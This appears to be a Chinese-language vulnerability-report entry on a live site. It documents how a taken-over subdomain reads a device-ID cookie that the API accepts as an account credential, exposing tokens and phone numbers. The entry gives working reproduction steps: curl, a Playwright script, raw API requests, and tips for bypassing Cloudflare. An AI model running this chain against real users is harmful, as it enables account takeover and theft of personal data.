# 子域被第三方接管 → 读出父域非 HttpOnly udid Cookie → AppApi register_anon 换 token → 手机号明文

> 同一失陷子域的**第二条变现路径**：不走 accessToken/ses_id（见 KB 901），而是把「设备标识 Cookie」当账号凭据。
> `register_anon` 原语本身见 KB 869；本条补上它的**获取端**——udid 是怎么被第三方 origin 零成本拿到的。

## 1. 链路与根因

```
[受害浏览器] 访问 www.<brand>.com/?udid=<UDID>
        │  服务端按参数原值下发：Set-Cookie: udid=<UDID>; domain=.<brand>.com; Path=/  (无 HttpOnly)
        ▼
[第三方接管的 <app>.<saas>.<brand>.com]  页面内 JS 读 document.cookie ⇒ udid=<UDID>
        │  无任何凭据，只把这个值当 HTTP 头
        ▼
[AppApi] POST /login_api.php?data={"action":"register_anon"}  x-udid: <UDID>
        │  200 → 同一响应即含 token + member_phone_phone/country
        ▼
[受害者账号]  token 可用于 get_user_data / patch_user（改邮箱+口令 → 完整接管）
```

两个缺陷叠加才成立：

1. **写入面过宽**：设备标识被写成 `domain=<brand>.com` 且**非 HttpOnly** 的 Cookie，父域下任意子域（包括已被第三方占用的）都能读。
2. **校验面过窄**：服务端把同一枚设备标识当作账号凭据，`register_anon` 幂等取号时只认 `x-udid`，不要求 token/Cookie/口令。

## 2. 前置条件

- 存在已被与品牌无关的第三方应用顶替的子域（判定见 KB 765：DNS CNAME 悬空 + 页面内容/静态资源全指向陌生域）。
- 主站按查询参数原值下发 udid Cookie，属性为 `domain=.<brand>.com`、`Path=/`、**无 HttpOnly**。
- 目标账号来源为 App/WebView 的 `register_anon`，且浏览器里的 udid Cookie 与账号创建时的 `x-udid` 同值。
- AppApi 直通域可达（本目标 `iappapi` 直通；`aappapi` 带全套 `x-*` 头会被 Cloudflare challenge）。
- 工具：Playwright Chromium（读 Cookie）+ curl_cffi `impersonate=chrome124` 或 `curl --noproxy '*'`。

## 3. 复现

### Step 1 父域 Cookie 属性（1 发，零凭据）

```bash
curl -sk --noproxy '*' -D - -o /dev/null \
  'https://www.<brand>.com/?udid=<UDID>'
```

期望：

```http
HTTP/1.1 200 OK
Set-Cookie: udid=<UDID>; Max-Age=31536000; domain=<brand>.com; Path=/
```

判据：`domain=<brand>.com`（父域）+ 头里**没有 HttpOnly**。正文中 `<UDID>` 应多次出现（本目标 8 次）。

### Step 2 第三方子域可读（Playwright）

```python
from playwright.sync_api import sync_playwright

UDID = "<UDID>"
with sync_playwright() as p:
    b = p.chromium.launch(headless=True, args=["--no-proxy-server"])
    ctx = b.new_context(user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                                   "AppleWebKit/537.36 (KHTML, like Gecko) "
                                   "Chrome/131.0.0.0 Safari/537.36")
    pg = ctx.new_page()
    pg.goto(f"https://www.<brand>.com/?udid={UDID}")      # 主站下发 Cookie
    pg.goto("https://<app>.<saas>.<brand>.com/")          # 进入被接管子域
    print("document.cookie =", pg.evaluate("document.cookie"))
    print([(c["name"], c["domain"], c["httpOnly"]) for c in ctx.cookies()])
```

期望：`document.cookie` 中出现 `udid=<UDID>`；`ctx.cookies()` 中该条 `domain=".<brand>.com"`、`httpOnly=false`。

> 注意：即使子域本轮被 Cloudflare 挑战挡成 403 `Just a moment...`，`page.evaluate('document.cookie')` 依然可读；
> 「子域是否已被接管」与「Cookie 是否可读」是两个独立取证，不要因为 403 就判阴性。

阴性对照：

- 干净 context（从未访问主站）→ `document.cookie` 为空；
- 仅 host-only 的无关 Cookie → 不出现在子域上下文。

### Step 3 核心：Cookie 值即设备凭据（1 发，直接回手机号）

```http
POST /login_api.php?data={"action":"register_anon"} HTTP/1.1
Host: iappapi.<brand>.com
x-os: android
x-app-ver: 1663
x-client-version: 6.53
x-meta-ver: 14
x-udid: <UDID>
User-Agent: Android Version/1663 (Investing.com; 6.53)
Accept: application/json
Content-Length: 0
```

期望（200 / 约 827B）：

```json
{"data":{"user_ID":"<UID>",
         "user_email":"<...>@anonymreg.<brand>.com",
         "user_status":"Active",
         "user_type":"siteMember",
         "verified_by":"none",
         "member_phone_country":"+1",
         "member_phone_phone":"<11 位号码>",
         "is_anonymous":true,
         "token":"<REDACTED>"},
 "system":{"status":"ok"}}
```

**关键**：`member_phone_phone` / `member_phone_country` 在 `register_anon` 的**同一响应**里就返回了，
不需要再调 `get_user_data`；这一发同时也是账号登录态（token）。

### Step 4 复核（可选，双域同型）

```http
GET /login_api.php?data={"action":"get_user_data"} HTTP/1.1
Host: iappapi.<brand>.com
x-udid: <UDID>
x-token: <Step 3 的 token>
Accept: application/json
```

期望 200 / 约 830B：`user_ID`、`member_phone_country`、`member_phone_phone`、`member_phone_country_code` 全量回显。
把 Host 换成 `aappapi.<brand>.com` 发同一请求 → 200 / 830B 逐字段同型，可作双通道交叉验证。

### Step 5 影响升级（引用，不在本条重复）

拿该 token 走 `patch_user` 改邮箱 + 口令，即可在 www 侧正常登录完成接管（详见 KB 869 Step 5）。

## 4. 判据表

| 现象 | 结论 |
|---|---|
| 父域 Set-Cookie `domain=<brand>`、无 HttpOnly | 跨子域可读的前提成立 |
| 子域上下文 `document.cookie` 含 udid | 第三方 origin 已拿到设备标识 |
| `register_anon` 200 且回 token + `member_phone_*` | **端到端成立**（账号接管 + 手机号明文） |
| `register_anon` 200 但手机号为空、`is_anonymous:true` | 该 udid 只有空匿名号：目标未绑手机，或不是 App 来源 |
| `{"data":{},"display_message":"user not exist"}` | token 与 x-udid 不配对，或 udid 字符串被改写 |
| 子域 403 `Just a moment...` | CF 挑战，不构成阴性；改用 page.evaluate 取证 |

## 5. 边界（必须写进报告，否则误报）

- **只对 App/WebView/`register_anon` 来源、且浏览器 udid Cookie 与账号创建时 x-udid 同值的账号成立。**
- `www` 侧 `register_new` 建的会员账号，以及 `www` 自行生成的 32hex 随机 udid，属于**另一命名空间**：
  用该值打 `register_anon` 只会新建一个独立匿名账号，不回该会员（阴性对照见 KB 869 第 7 节）。
- 本条命中的账号仍是 `is_anonymous:true`，但已绑定手机号 —— 即**不必等用户补全资料**，只要绑过号就能读。
- 不可反向：不能由手机号推出 udid。本条价值在于「子域接管把 udid 的获取成本降到 0（受害者一次浏览）」。
- 只读复现即可定论，不要为了验证去 `patch_user` 改真实用户记录。

## 6. 常见失败原因

1. **打错域**：`aappapi` 带全套 `x-*` 头会被 Cloudflare challenge，走 `iappapi`；普通 `requests` 可能被边缘拦，换 `curl_cffi impersonate=chrome124`。
2. **udid 被改写**：Cookie 原值原样放进 `x-udid`，不改大小写、不加冒号、不做二次 URL 编码。
3. **新 context 直接开子域**：读不到 udid——Cookie 由主站下发，必须先访问 `www/?udid=` 或受害浏览器里已有。
4. **把 403 挑战当成不可利用**：CF 只是本轮网络侧拦截；Cookie 可读性用 `page.evaluate` 单独证。
5. **多做请求**：`register_anon` 一发就回手机号，不必再打 `get_user_data` 刷告警（复核时才用）。
6. **在错误账号类型上下结论**：先按 KB 869 的阴性对照确认账号来源，否则会把「新建匿名号」误判为漏洞不成立。

## 7. 影响面

- 一枚由主站下发的非 HttpOnly 父域 udid Cookie，经任意被接管的子域即可读出；该值等价 AppApi 账号凭据。
- 后果：读取该设备来源账号的邮箱/姓名/`member_phone_*`（手机号明文），并可进一步改邮箱+口令完成接管。
- 前置成本极低：攻击者无需账号、Cookie、CSRF，也无需向受害者浏览器写任何 Cookie（区别于 KB 901 的 cookie tossing，本条纯读取）。